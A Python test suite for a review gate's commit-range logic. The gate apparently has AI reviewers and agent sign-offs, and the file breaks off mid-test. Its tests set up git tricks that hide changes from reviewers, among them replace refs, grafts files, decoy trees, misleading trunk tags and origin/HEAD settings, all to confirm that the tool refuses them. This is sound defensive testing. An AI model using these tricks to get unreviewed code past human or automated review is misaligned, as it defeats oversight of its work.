"""Tests for wfctl._review: commit ranges, run records, reports, and relays."""
from __future__ import annotations

import json
import os
import re
import subprocess
from collections.abc import Mapping
from pathlib import Path

import pytest

from tests.conftest import BRANCH_ID, give_id
from wfctl import _review, _review_config, _review_notes

from wfctl.core import _paths
from wfctl._review_config import Group, Reviewer
from wfctl.evidence._folders import start_lock_path
from tests.conftest import folders_of


def git(cwd: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-C", str(cwd), *args], check=True, capture_output=True, text=True,
    ).stdout.strip()


def commit(repo: Path, name: str, text: str | None = None) -> str:
    """Commit the file `name`, holding `text` or its own name, and return the
    commit's full sha."""
    (repo / name).write_text(text if text is not None else f"{name}\n")
    git(repo, "add", name)
    git(repo, "commit", "-q", "-m", name)
    return git(repo, "rev-parse", "HEAD")


def agent_signs(monkeypatch: pytest.MonkeyPatch, agent_dir: Path, sha: str, after: str | None) -> None:
    """The agent's sign-off on `sha`, with the notes counting it. The tests that
    use this ask where a counted sign-off sits among the commits, so they skip
    the rounds and notes it would take to earn one."""
    _review.agent_sign_off(agent_dir, sha, after)
    monkeypatch.setattr(_review_notes, "counted_agent_sign_offs", lambda *_, **__: (sha,))


def review_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """A clone on branch `637-x`, one commit past `main`, with a bare `origin`
    whose HEAD names `main`.

    `origin/HEAD` is set by hand because a clone of an empty bare repository
    doesn't record it, and `trunk_branch` reads it first. `-b main` is explicit
    since CI sets `init.defaultBranch master`.
    """
    origin = tmp_path / "origin.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(origin)], check=True)
    repo = tmp_path / "work"
    subprocess.run(["git", "init", "-q", "-b", "main", str(repo)], check=True)
    for key, val in (("user.email", "test@test.com"), ("user.name", "Test")):
        git(repo, "config", key, val)
    commit(repo, "init")
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-q", "-u", "origin", "main")
    git(repo, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main")
    git(repo, "checkout", "-q", "-b", "637-x")
    give_id(repo, "637-x")
    for name in ("WFCTL_BRANCH", "WFCTL_STATE_DIR", "WFCTL_REPO_ROOT", "WFCTL_SPEC_DIR"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "xdg"))
    return repo


def push_to_main(tmp_path: Path, repo: Path, name: str, text: str | None = None) -> str:
    """Land a commit on `origin/main` from a second clone, and fetch it.

    The local `main` stays where it was, which is the stale trunk a person's
    checkout usually has.
    """
    other = tmp_path / f"other-{len(list(tmp_path.glob('other-*')))}"
    subprocess.run(["git", "clone", "-q", str(tmp_path / "origin.git"), str(other)], check=True)
    for key, val in (("user.email", "test@test.com"), ("user.name", "Test")):
        git(other, "config", key, val)
    sha = commit(other, name, text)
    git(other, "push", "-q", "origin", "main")
    git(repo, "fetch", "-q", "origin")
    return sha


def report(head: str, *, verdict: str = "Verdict: Approve") -> str:
    return f"Reviewed: {head[:7]}\n\nNo findings.\n\n{verdict}\n"


SECURITY = Group(
    "security", "reviewing-security",
    tuple(Reviewer(f"s{i}", "claude", None) for i in (1, 2, 3)),
)


@pytest.fixture
def repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    return review_repo(tmp_path, monkeypatch)


@pytest.fixture
def state(tmp_path: Path) -> Path:
    d = tmp_path / "state"
    d.mkdir()
    return d


def complete(
    repo: Path, state: Path, group: Group = SECURITY, branch: str | None = None,
) -> _review.Started:
    """Start a run of `group` and write a counted report for every reviewer. If
    `branch` is given, the round records it, as `wfctl review start` does."""
    started = _review.start(
        repo, folders_of(state), group, cap=9, branch=branch,
        rounds_dir=_paths.resolve_round_dir(repo, branch) if branch else None,
    )
    assert started.run is not None
    for r in started.expected:
        started.run.new_file(f"{r}.md").write_text(report(started.head))
    assert _review.check(folders_of(state), group.name).complete
    return started


# --- range ---------------------------------------------------------------------


def test_range_of_a_first_run_starts_where_the_branch_left_main(repo: Path) -> None:
    """With no review on record, every commit the branch added is unreviewed,
    and nothing that was already on `main` is (FR-007)."""
    first = commit(repo, "a")
    second = commit(repo, "b")

    found = _review.commit_range(repo, second, None)

    assert found.base == git(repo, "merge-base", "HEAD", "origin/main")
    assert found.commits == (second, first)


def test_range_of_a_later_run_starts_after_the_last_reviewed_commit(repo: Path) -> None:
    """A review covers what came after the last one, so a fix commit isn't read
    alongside the whole branch again."""
    reviewed = commit(repo, "a")
    fix = commit(repo, "fix")

    found = _review.commit_range(repo, fix, reviewed)

    assert found.base == reviewed
    assert found.commits == (fix,)


def test_range_after_a_rebase_falls_back_to_the_merge_base(repo: Path) -> None:
    """A rebase leaves the last reviewed commit off the branch. Starting there
    would list commits from a history the branch no longer has, so the next
    review covers the whole branch instead."""
    reviewed = commit(repo, "a")
    git(repo, "reset", "-q", "--hard", "main")
    rewritten = commit(repo, "a-rewritten")

    found = _review.commit_range(repo, rewritten, reviewed)

    assert found.base == git(repo, "merge-base", "HEAD", "origin/main")
    assert found.commits == (rewritten,)


def test_range_leaves_out_commits_and_the_merge_that_came_in_from_main(
    tmp_path: Path, repo: Path
) -> None:
    """Merging `main` brings in commits the branch didn't write, and a merge
    commit nobody needs to review. Counting either would force a review round
    after every merge (US2 scenario 4)."""
    reviewed = commit(repo, "a")
    from_main = push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    merge = git(repo, "rev-parse", "HEAD")
    own = commit(repo, "b")

    found = _review.commit_range(repo, own, reviewed)

    assert found.commits == (own,)
    assert from_main not in found.commits
    assert merge not in found.commits


def test_range_reads_origin_main_so_a_stale_local_main_hides_nothing(
    tmp_path: Path, repo: Path
) -> None:
    """A person's local `main` usually trails `origin/main`. Excluding only
    the local branch would list everything merged since as the branch's own
    work."""
    reviewed = commit(repo, "a")
    from_main = push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    own = commit(repo, "b")

    assert _review.trunk_refs(repo) == ["refs/remotes/origin/main", "refs/heads/main"]
    assert git(repo, "rev-parse", "main") != git(repo, "rev-parse", "origin/main")
    found = _review.commit_range(repo, own, reviewed)
    assert from_main not in found.commits
    assert found.commits == (own,)


def test_trunk_refs_leave_out_a_local_branch_that_does_not_exist(repo: Path) -> None:
    """`--not main` with no `main` is a git error, which would read as the
    whole range failing."""
    git(repo, "branch", "-q", "-D", "main")
    assert _review.trunk_refs(repo) == ["refs/remotes/origin/main"]


def test_range_is_empty_at_or_behind_the_last_reviewed_commit(repo: Path) -> None:
    """Reviewed commits that aren't pushed yet put the head GitHub knows behind
    the last reviewed commit. Every ancestor of a reviewed commit was covered,
    so falling back to the merge base there would list the whole branch as
    unreviewed (R3 item 3)."""
    older = commit(repo, "a")
    reviewed = commit(repo, "b")

    assert _review.commit_range(repo, reviewed, reviewed).commits == ()
    assert _review.commit_range(repo, older, reviewed).commits == ()


def test_range_with_no_trunk_branch_names_the_trunk_key(repo: Path) -> None:
    """Without a trunk there is no merge base to start a first review from, and
    the person can fix that only by declaring one."""
    (repo / "wfctl.json").write_text(json.dumps({"trunk": "nope"}))
    head = commit(repo, "a")

    with pytest.raises(_review.NoTrunk) as raised:
        _review.commit_range(repo, head, None)
    assert str(raised.value) == "can't find the trunk branch; set trunk in wfctl.json"


def test_range_restarts_at_the_merge_base_when_the_state_dir_is_empty(
    tmp_path: Path, repo: Path, state: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Losing the state directory costs one larger review and lets nothing
    through, which is why the records can live outside the repository
    (`622-review-records-in-state-dir.md`, Verification)."""
    commit(repo, "a")
    complete(repo, state)
    head = commit(repo, "b")
    empty = tmp_path / "empty"
    empty.mkdir()
    monkeypatch.setenv("WFCTL_STATE_DIR", str(empty))
    from wfctl.core._paths import resolve_agent_dir

    started = _review.start(repo, folders_of(resolve_agent_dir(repo, "637-x")), SECURITY, cap=9)

    assert started.base == git(repo, "merge-base", "HEAD", "origin/main")
    assert started.commits[0] == head
    assert len(started.commits) == 2


def test_every_git_call_in_the_range_takes_the_callers_timeout(
    tmp_path: Path, repo: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The guard will call these with a 5-second bound, before every Bash call
    that names a PR command. One unbounded call is a hook that can hang the
    agent's shell. The merge from `main` is there so the calls that judge a
    merge are recorded too."""
    reviewed = commit(repo, "a")
    push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    head = commit(repo, "b")
    real = subprocess.run
    seen: list[object] = []

    def recording(args: list[str], **kwargs: object) -> object:
        if args and args[0] == "git":
            seen.append(kwargs.get("timeout"))
        return real(args, **kwargs)  # type: ignore[call-overload]

    monkeypatch.setattr(subprocess, "run", recording)
    _review.commit_range(repo, head, reviewed, timeout=5)
    _review.commit_range(repo, head, "0" * 40, timeout=5)

    assert seen
    assert set(seen) == {5}


def test_range_works_beside_a_path_named_after_the_trunk(repo: Path) -> None:
    """git reads a bare `main` as a path too when one exists, and an untracked
    build output or a `main/` folder made `rev-list` refuse the range as
    ambiguous, so `review start` failed in that repository every time."""
    reviewed = commit(repo, "a")
    head = commit(repo, "b")
    (repo / "main").mkdir()

    assert _review.commit_range(repo, head, reviewed).commits == (head,)


def test_range_keeps_a_merge_edited_before_it_was_committed(
    tmp_path: Path, repo: Path
) -> None:
    """An edit made during a merge exists only in the merge commit. Dropping
    every merge meant a branch whose only new commit was that merge read as
    up to date, and nobody reviewed the edit."""
    reviewed = commit(repo, "a")
    push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-commit", "origin/main")
    (repo / "a").write_text("edited in the merge\n")
    git(repo, "add", "a")
    git(repo, "commit", "-q", "--no-edit")
    merge = git(repo, "rev-parse", "HEAD")

    assert _review.commit_range(repo, merge, reviewed).commits == (merge,)


def test_range_keeps_a_conflict_resolved_by_keeping_the_branchs_side(
    tmp_path: Path, repo: Path
) -> None:
    """Keeping one side is the most common resolution, and here it undoes the
    fix `main` made to the same line. `diff-tree --cc` printed nothing for it,
    since the result matches a parent, so the merge left the range unreviewed."""
    reviewed = commit(repo, "init", "branch edit\n")
    push_to_main(tmp_path, repo, "init", "security fix\n")
    conflicted = subprocess.run(
        ["git", "-C", str(repo), "merge", "-q", "--no-edit", "origin/main"],
        capture_output=True,
    )
    assert conflicted.returncode == 1
    git(repo, "checkout", "--ours", "init")
    git(repo, "add", "init")
    git(repo, "commit", "-q", "--no-edit")
    merge = git(repo, "rev-parse", "HEAD")

    assert _review.commit_range(repo, merge, reviewed).commits == (merge,)


def test_range_keeps_a_merge_that_discards_mains_changes(
    tmp_path: Path, repo: Path
) -> None:
    """`git merge -s ours` records `main` as merged and keeps none of it, so
    landing the branch deletes `main`'s work with no conflict to notice."""
    reviewed = commit(repo, "a")
    push_to_main(tmp_path, repo, "fix")
    git(repo, "merge", "-q", "-s", "ours", "--no-edit", "origin/main")
    merge = git(repo, "rev-parse", "HEAD")

    assert _review.commit_range(repo, merge, reviewed).commits == (merge,)


def test_range_leaves_out_a_clean_merge_of_nearby_lines(
    tmp_path: Path, repo: Path
) -> None:
    """Both sides editing lines close together in one file put one hunk of
    each parent in `diff-tree --cc`, so a merge git made on its own forced a
    review round (US2 scenario 4)."""
    commit(repo, "a")
    push_to_main(tmp_path, repo, "f", "1\n2\n3\n4\n")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    reviewed = commit(repo, "f", "one\n2\n3\n4\n")
    push_to_main(tmp_path, repo, "f", "1\n2\nthree\n4\n")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    own = commit(repo, "b")

    assert (repo / "f").read_text() == "one\n2\nthree\n4\n"
    assert _review.commit_range(repo, own, reviewed).commits == (own,)


def test_range_keeps_a_merge_of_a_history_with_no_common_commit(repo: Path) -> None:
    """A merged orphan branch shares no commit with the branch, and
    `merge-tree` refuses to redo that merge, so every `review start` on such a
    branch failed with a git error."""
    reviewed = commit(repo, "a")
    git(repo, "checkout", "-q", "--orphan", "vendor")
    git(repo, "rm", "-q", "-r", "-f", ".")
    vendored = commit(repo, "lib")
    git(repo, "checkout", "-q", "637-x")
    git(repo, "merge", "-q", "--no-edit", "--allow-unrelated-histories", "vendor")
    merge = git(repo, "rev-parse", "HEAD")
    own = commit(repo, "b")

    found = _review.commit_range(repo, own, reviewed).commits
    assert set(found) == {vendored, merge, own}


def test_range_refuses_a_shallow_clone(tmp_path: Path, repo: Path) -> None:
    """`rev-list` can't list commits past a shallow cut, so a completed run
    marked them reviewed unseen. A merge whose parents' shared commit was cut
    was also redone against an older base, and one that kept a file `main`
    deleted matched its redo and left the range."""
    commit(repo, "a")
    head = commit(repo, "b")
    git(repo, "checkout", "-q", "main")
    shallow = tmp_path / "shallow"
    subprocess.run(
        ["git", "clone", "-q", "--depth", "1", "--no-single-branch",
         f"file://{repo}", str(shallow)],
        check=True,
    )
    git(shallow, "checkout", "-q", "637-x")

    with pytest.raises(_review.ShallowClone, match="git fetch --unshallow"):
        _review.commit_range(shallow, head, None)


def test_the_first_group_branch_check_refuses_a_shallow_clone(
    tmp_path: Path, repo: Path,
) -> None:
    """`reviewed_on_branch` reads membership from `branch_commits`, which has
    no refusals of its own. A shallow clone would hide a first-group review
    past the cut and owe the group again, so the check refuses as the range
    does."""
    commit(repo, "a")
    head = commit(repo, "b")
    git(repo, "checkout", "-q", "main")
    shallow = tmp_path / "shallow"
    subprocess.run(
        ["git", "clone", "-q", "--depth", "1", "--no-single-branch",
         f"file://{repo}", str(shallow)],
        check=True,
    )
    git(shallow, "checkout", "-q", "637-x")

    with pytest.raises(_review.ShallowClone, match="git fetch --unshallow"):
        _review.reviewed_on_branch(
            shallow, head, "rabbit", {"rabbit": head}, (), (), None, branch=None, trunk=None,
        )


def test_the_first_group_branch_check_refuses_a_replace_ref(repo: Path) -> None:
    """A replace ref can make `git show` read other content than the commit
    the first group reviewed, so the check refuses it as the range does."""
    base = commit(repo, "a")
    head = commit(repo, "b")
    git(repo, "replace", head, base)

    with pytest.raises(_review.ReviewError, match="replace"):
        _review.reviewed_on_branch(
            repo, head, "rabbit", {"rabbit": head}, (), (), None, branch=None, trunk=None,
        )


def test_range_judges_a_feature_head_from_the_main_checkout(repo: Path) -> None:
    """The merge gate judges a pull request's head from the `main` checkout. A
    check that compared the trunk with the checked-out branch refused every
    range computed there, since the checkout is on the trunk itself."""
    first = commit(repo, "a")
    head = commit(repo, "b")
    git(repo, "checkout", "-q", "main")

    assert set(_review.commit_range(repo, head, None).commits) == {first, head}
    found = _review.commit_range(repo, head, None, branch="637-x")
    assert set(found.commits) == {first, head}


def replace_ref(repo: Path, kind: str, first: str, head: str) -> str:
    """Make a replace ref of `kind` against a branch whose commits are `first`
    and `head`, and return the object it replaces."""
    main = git(repo, "rev-parse", "main")
    if kind == "graft-out":
        git(repo, "replace", "--graft", head, main)
        return head
    if kind == "same-tree-graft":
        decoy = git(repo, "commit-tree", f"{head}^{{tree}}", "-m", "decoy")
        git(repo, "replace", "--graft", head, decoy)
        return head
    if kind == "blob":
        blob = git(repo, "rev-parse", f"{head}:b")
        benign = subprocess.run(
            ["git", "hash-object", "-w", "--stdin"], cwd=repo, input="benign\n",
            capture_output=True, text=True, check=True,
        ).stdout.strip()
        git(repo, "replace", blob, benign)
        return blob
    target = first if kind == "listed-commit" else main
    (repo / "other").write_text("other\n")
    git(repo, "add", "other")
    tree = git(repo, "write-tree")
    git(repo, "reset", "-q", "other")
    git(repo, "replace", target, git(repo, "commit-tree", tree, "-m", "other"))
    return target


@pytest.mark.parametrize(
    "kind", ["graft-out", "same-tree-graft", "blob", "listed-commit", "parent-commit"],
)
def test_range_refuses_any_replace_ref(repo: Path, kind: str) -> None:
    """wfctl lists commits with `--no-replace-objects`, and a reviewer reads
    them with a plain `git show`, which honors replace refs. A check of the
    replaced commit's tree let three kinds through: a replaced blob showed
    other file content, and a graft onto a parent with the same tree showed an
    empty diff, so the real change went unread. Grafting commits out made the
    reviewer's diff span them all, against a range listing them one by one.
    The remedy deletes each ref by its full name, since `git replace -d`
    resolves its argument as an object and can't reach every name."""
    first = commit(repo, "a")
    head = commit(repo, "b")
    replaced = replace_ref(repo, kind, first, head)

    with pytest.raises(_review.ReviewError, match=f"git update-ref --no-deref -d refs/replace/{replaced}$"):
        _review.commit_range(repo, head, None)


def test_range_keeps_a_merge_of_more_than_two_branches(repo: Path) -> None:
    """An octopus merge has no single two-parent redo to compare against, so
    nothing can show git made it unaided, and it stays in the range."""
    reviewed = commit(repo, "a")
    for name in ("b1", "b2"):
        git(repo, "checkout", "-q", "-b", name, reviewed)
        commit(repo, name)
    git(repo, "checkout", "-q", "637-x")
    git(repo, "merge", "-q", "--no-ff", "--no-edit", "b1", "b2")
    merge = git(repo, "rev-parse", "HEAD")

    assert len(git(repo, "rev-list", "--parents", "-1", merge).split()) == 4
    assert merge in _review.commit_range(repo, merge, reviewed).commits


def test_range_ignores_a_tag_named_after_the_trunk(repo: Path) -> None:
    """git resolves a short `main` to a tag before the branch, so a tag named
    `main` on the branch's own commit made that commit read as already on the
    trunk."""
    own = commit(repo, "a")
    git(repo, "tag", "main", own)

    assert _review.commit_range(repo, own, None).commits == (own,)


def test_range_reads_origin_main_when_origin_head_is_not_set(
    tmp_path: Path, repo: Path
) -> None:
    """A remote added with `git remote add` has no `origin/HEAD`, so the trunk
    resolves to the local `main`. A stale local `main` then made every commit
    merged in from `origin/main` read as the branch's own work."""
    reviewed = commit(repo, "a")
    from_main = push_to_main(tmp_path, repo, "m1")
    git(repo, "merge", "-q", "--no-edit", "origin/main")
    own = commit(repo, "b")
    git(repo, "symbolic-ref", "--delete", "refs/remotes/origin/HEAD")

    assert _review.trunk_refs(repo) == ["refs/remotes/origin/main", "refs/heads/main"]
    found = _review.commit_range(repo, own, reviewed)
    assert from_main not in found.commits
    assert found.commits == (own,)


def single_branch_clone(tmp_path: Path, repo: Path, branch: str = "637-x") -> Path:
    """A clone that fetched only `branch` from `origin`, the way
    `git clone --single-branch --branch <branch>` makes one."""
    git(repo, "push", "-q", "origin", "637-x")
    clone = tmp_path / f"single-{branch}"
    subprocess.run(
        ["git", "clone", "-q", "--single-branch", "--branch", branch,
         str(tmp_path / "origin.git"), str(clone)],
        check=True,
    )
    for key, val in (("user.email", "test@test.com"), ("user.name", "Test")):
        git(clone, "config", key, val)
    return clone


@pytest.mark.parametrize("parent", ["main", "same-tree"])
def test_range_refuses_a_grafts_file(repo: Path, parent: str) -> None:
    """A `.git/info/grafts` line rewrites a commit's parents, and
    `--no-replace-objects` doesn't turn it off. wfctl now ignores the file,
    but a reviewer's `git show` still reads it, so a line pointing the head at
    a parent with its own tree showed the reviewer an empty diff."""
    commit(repo, "a")
    head = commit(repo, "b")
    onto = (
        git(repo, "rev-parse", "main") if parent == "main"
        else git(repo, "commit-tree", f"{head}^{{tree}}", "-m", "decoy")
    )
    grafts = Path(git(repo, "rev-parse", "--path-format=absolute", "--git-path", "info/grafts"))
    grafts.parent.mkdir(parents=True, exist_ok=True)
    grafts.write_text(f"{head} {onto}\n")

    with pytest.raises(_review.ReviewError, match="grafts"):
        _review.commit_range(repo, head, None)


@pytest.mark.parametrize("form", ["nested", "upper", "suffixed", "longer", "not an id"])
def test_range_refuses_a_replace_ref_under_any_name(repo: Path, form: str) -> None:
    """Git reads a replace ref's name after its last `/`, in either case, and
    ignores what follows the id, so a check for exactly 40 or 64 lowercase hex
    digits let four names through that swapped what a reviewer read. A name
    git ignores is refused too, since its remedy works for any name."""
    head = commit(repo, "a")
    blob = git(repo, "rev-parse", f"{head}:a")
    name = {
        "nested": f"x/{blob}",
        "upper": blob.upper(),
        "suffixed": f"{blob}zz",
        "longer": f"{blob}0",
        "not an id": "foo",
    }[form]
    git(repo, "update-ref", f"refs/replace/{name}", git(repo, "rev-parse", "main:"))

    with pytest.raises(
        _review.ReviewError, match=re.escape(f"git update-ref --no-deref -d refs/replace/{name}")
    ):
        _review.commit_range(repo, head, None)


@pytest.mark.parametrize("base", [None, "refs/other/", "refs/other"])
def test_range_refusal_prints_a_remedy_that_deletes_every_replace_ref(
    repo: Path, monkeypatch: pytest.MonkeyPatch, base: str | None
) -> None:
    """`git update-ref -d` deletes one ref and reads a second name as the
    value the first must hold, so one command naming every ref deleted none of
    two and failed outright on three. The remedy builds each name from
    `GIT_REPLACE_REF_BASE`, which no test had set, and older git strips a base
    with no trailing slash literally. Newer git, 2.55 on CI and 2.56 on
    Alpine, aborts every command that reads objects under such a base, so a
    reviewer's `git show` hides nothing there and the range refuses on git's
    own failure. The refs are made before the base is set, since `update-ref`
    aborts under it too. The test runs the remedy as printed."""
    head = commit(repo, "a")
    namespace = (base or "refs/replace/").rstrip("/")
    for name in ("a", "b", "c"):
        git(repo, "update-ref", f"{namespace}/{name}", git(repo, "rev-parse", "main:"))
    if base is not None:
        monkeypatch.setenv("GIT_REPLACE_REF_BASE", base)

    if subprocess.run(["git", "replace", "-l"], cwd=repo, capture_output=True).returncode:
        with pytest.raises(_review.ReviewError, match="git replace failed"):
            _review.commit_range(repo, head, None)
        return
    with pytest.raises(_review.ReviewError) as refused:
        _review.commit_range(repo, head, None)
    remedy = str(refused.value).split("remove each with ", 1)[1]
    subprocess.run(remedy, shell=True, cwd=repo, check=True)

    assert git(repo, "replace", "-l") == ""


def test_range_refusal_deletes_a_symbolic_replace_ref_and_not_its_target(repo: Path) -> None:
    """Git honors a symbolic ref under `refs/replace/`, and `update-ref -d`
    follows one unless told not to, so the remedy deleted the branch it
    pointed at and left the replace ref in place to refuse again."""
    head = commit(repo, "a")
    git(repo, "branch", "side")
    git(repo, "symbolic-ref", f"refs/replace/{head}", "refs/heads/side")

    with pytest.raises(_review.ReviewError) as refused:
        _review.commit_range(repo, head, None)
    remedy = str(refused.value).split("remove each with ", 1)[1]
    subprocess.run(remedy, shell=True, cwd=repo, check=True)

    assert git(repo, "replace", "-l") == ""
    assert git(repo, "rev-parse", "--verify", "refs/heads/side") == head


def test_range_refuses_an_empty_replace_ref_base_with_a_remedy_that_clears_it(
    repo: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Git takes an empty `GIT_REPLACE_REF_BASE` as given, so `replace -l`
    lists every ref in the repository. The remedy named
    `refs/replace/refs/heads/main`, which doesn't exist, so deleting it did
    nothing and every review stayed refused."""
    head = commit(repo, "a")
    monkeypatch.setenv("GIT_REPLACE_REF_BASE", "")

    with pytest.raises(_review.ReviewError, match="unset GIT_REPLACE_REF_BASE$"):
        _review.commit_range(repo, head, None)


def test_range_refuses_a_grafts_file_of_only_whitespace(repo: Path) -> None:
    """The record refuses a grafts file with any content, and the check
    stripped whitespace first, so a file of blank lines passed it."""
    head = commit(repo, "a")
    grafts = Path(git(repo, "rev-parse", "--path-format=absolute", "--git-path", "info/grafts"))
    grafts.parent.mkdir(parents=True, exist_ok=True)
    grafts.write_text("\n \n")

    with pytest.raises(_review.ReviewError, match="grafts"):
        _review.commit_range(repo, head, None)


def test_range_lists_when_the_grafts_variable_is_empty(
    repo: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Git reads no grafts file when `GIT_GRAFT_FILE` is set and empty, and
    `rev-parse --git-path` refuses the empty value, so every review failed
    with an error that named no remedy."""
    head = commit(repo, "a")
    monkeypatch.setenv("GIT_GRAFT_FILE", "")

    assert _review.commit_range(repo, head, None).commits == (head,)


def test_range_refuses_a_grafts_file_that_is_not_text(repo: Path) -> None:
    """Git reads a grafts file as bytes, and wfctl read it as UTF-8, so a file
    holding other bytes raised a decode error, which `review start` printed as
    a traceback rather than a refusal."""
    head = commit(repo, "a")
    grafts = Path(git(repo, "rev-parse", "--path-format=absolute", "--git-path", "info/grafts"))
    grafts.parent.mkdir(parents=True, exist_ok=True)
    grafts.write_bytes(b"\xff\xfe\x00bad\n")

    with pytest.raises(_review.ReviewError, match="grafts"):
        _review.commit_range(repo, head, None)


@pytest.mark.parametrize("named", ["absolute", "relative", "trailing space"])
def test_range_refuses_a_grafts_file_named_by_the_environment(
    tmp_path: Path, repo: Path, monkeypatch: pytest.MonkeyPatch, named: str
) -> None:
    """A reviewer's git reads the grafts file `GIT_GRAFT_FILE` names in place
    of `.git/info/grafts`, so that is the file to look at. Git resolves a
    relative name from the top of the worktree, and wfctl resolved it from
    its own directory, so a run from a subdirectory missed the file. wfctl
    also stripped the path git printed, so a name ending in a space named
    another file."""
    commit(repo, "a")
    head = commit(repo, "b")
    grafts = {
        "absolute": tmp_path / "elsewhere",
        "relative": repo / "grafts",
        "trailing space": tmp_path / "elsewhere ",
    }[named]
    grafts.write_text(f"{head} {git(repo, 'rev-parse', 'main')}\n")
    (repo / "sub").mkdir()
    monkeypatch.chdir(repo / "sub")
    monkeypatch.setenv("GIT_GRAFT_FILE", "grafts" if named == "relative" else str(grafts))

    with pytest.raises(_review.ReviewError, match="unset GIT_GRAFT_FILE"):
        _review.commit_range(repo, head, None)


def test_range_refuses_a_tag_named_after_a_trunk_branch_the_clone_lacks(
    tmp_path: Path, repo: Path
) -> None:
    """A clone that fetched only the feature branch has no `main` branch, so
    the trunk lookup fell back to the short name, and git resolved it to a tag
    named `main` on the branch's own commit. Every commit up to the tag then
    read as already on the trunk."""
    commit(repo, "a")
    clone = single_branch_clone(tmp_path, repo)
    head = git(clone, "rev-parse", "HEAD")
    git(clone, "tag", "main", head)

    with pytest.raises(_review.NoTrunk):
        _review.commit_range(clone, head, None)


@pytest.mark.parametrize("checkout", ["as-cloned", "renamed", "detached"])
def test_range_refuses_a_single_branch_clone_whose_origin_head_names_the_branch(
    tmp_path: Path, repo: Path, checkout: str
) -> None:
    """In a clone of only the feature branch, `origin/HEAD` can point only at
    that branch. It then reads as the trunk, `--not` drops every commit on the
    branch, and `review start` reported the group up to date with nothing
    reviewed. Comparing branch names doesn't catch it after a rename or on a
    detached HEAD, so the refusal reads the clone's fetch refspec instead.
    `origin/HEAD` is set by hand, the way `git remote set-head` sets it."""
    commit(repo, "a")
    clone = single_branch_clone(tmp_path, repo)
    git(clone, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/637-x")
    if checkout == "renamed":
        git(clone, "branch", "-m", "637-x", "642-renamed")
    elif checkout == "detached":
        git(clone, "checkout", "-q", "--detach")
    head = commit(clone, "b")

    with pytest.raises(_review.ReviewError, match="fetches only"):
        _review.commit_range(clone, head, None)


def test_range_refusal_names_a_clone_that_fetches_no_branch(
    tmp_path: Path, repo: Path
) -> None:
    """With no fetch refspec at all, the refusal said "fetches only no
    branch"."""
    commit(repo, "a")
    clone = single_branch_clone(tmp_path, repo)
    git(clone, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/637-x")
    git(clone, "config", "--unset-all", "remote.origin.fetch")
    head = commit(clone, "b")

    with pytest.raises(_review.ReviewError, match="this clone fetches no branch from origin"):
        _review.commit_range(clone, head, None)


def test_range_reads_a_declared_trunk_in_a_single_branch_clone_of_it(
    tmp_path: Path, repo: Path
) -> None:
    """The refusal above names declaring the trunk as the way out, so a
    single-branch clone of `main` with `trunk` declared has to work."""
    clone = single_branch_clone(tmp_path, repo, "main")
    git(clone, "checkout", "-q", "-b", "642-y")
    (clone / "wfctl.json").write_text(json.dumps({"trunk": "main"}))
    head = commit(clone, "a")

    assert _review.commit_range(clone, head, None).commits == (head,)


def test_range_refuses_a_trunk_that_is_the_branch_under_review(
    repo: Path, state: Path
) -> None:
    """With `origin/HEAD` on the branch itself, every commit on it reads as
    already on the trunk. The guard refused that, but `review start` reported
    the group up to date with nothing reviewed."""
    commit(repo, "a")
    git(repo, "push", "-q", "origin", "637-x")
    git(repo, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/637-x")
    head = commit(repo, "b")

    with pytest.raises(_review.ReviewError, match="the branch under review"):
        _review.commit_range(repo, head, None, branch="637-x")
    with pytest.raises(_review.ReviewError, match="the branch under review"):
        _review.start(repo, folders_of(state), SECURITY, branch="637-x", cap=9)
    with pytest.raises(_review.ReviewError, match="the branch under review"):
        pending(repo, state, [SECURITY], head, branch="637-x")


def test_trunk_names_origin_branch_and_ignores_the_declared_trunk(repo: Path) -> None:
    """CI passes the PR's base branch, and a PR's own `wfctl.json` could name
    a trunk that already holds its head and pass with nothing reviewed (R14)."""
    commit(repo, "a")
    git(repo, "push", "-q", "origin", "637-x")
    head = commit(repo, "b")
    (repo / "wfctl.json").write_text(json.dumps({"trunk": "637-x"}))

    assert _review.trunk_refs(repo, trunk="main") == ["refs/remotes/origin/main"]
    assert len(_review.commit_range(repo, head, None, trunk="main").commits) == 2


def test_trunk_skips_the_single_branch_clone_refusal(tmp_path: Path, repo: Path) -> None:
    """The refusal guards against `origin/HEAD` naming the branch under review.
    A named trunk doesn't read `origin/HEAD`, so CI's checkout isn't refused."""
    clone = single_branch_clone(tmp_path, repo, "main")
    git(clone, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main")
    git(clone, "checkout", "-q", "-b", "642-y")
    head = commit(clone, "a")

    with pytest.raises(_review.ReviewError, match="fetches only"):
        _review.commit_range(clone, head, None)
    assert _review.commit_range(clone, head, None, trunk="main").commits == (head,)


def test_trunk_with_no_origin_branch_is_refused(repo: Path) -> None:
    """A base branch the clone never fetched has no commits to leave out, and
    a range with no trunk would list everything back to the root."""
    head = commit(repo, "a")

    with pytest.raises(_review.ReviewError, match="origin/develop doesn't exist"):
        _review.commit_range(repo, head, None, trunk="develop")


def test_trunk_that_names_the_branch_under_review_is_refused(repo: Path) -> None:
    """A PR whose base is its own branch would read every commit as already on
    the trunk."""
    git(repo, "push", "-q", "origin", "637-x")
    head = commit(repo, "a")

    with pytest.raises(_review.ReviewError, match="the branch under review"):
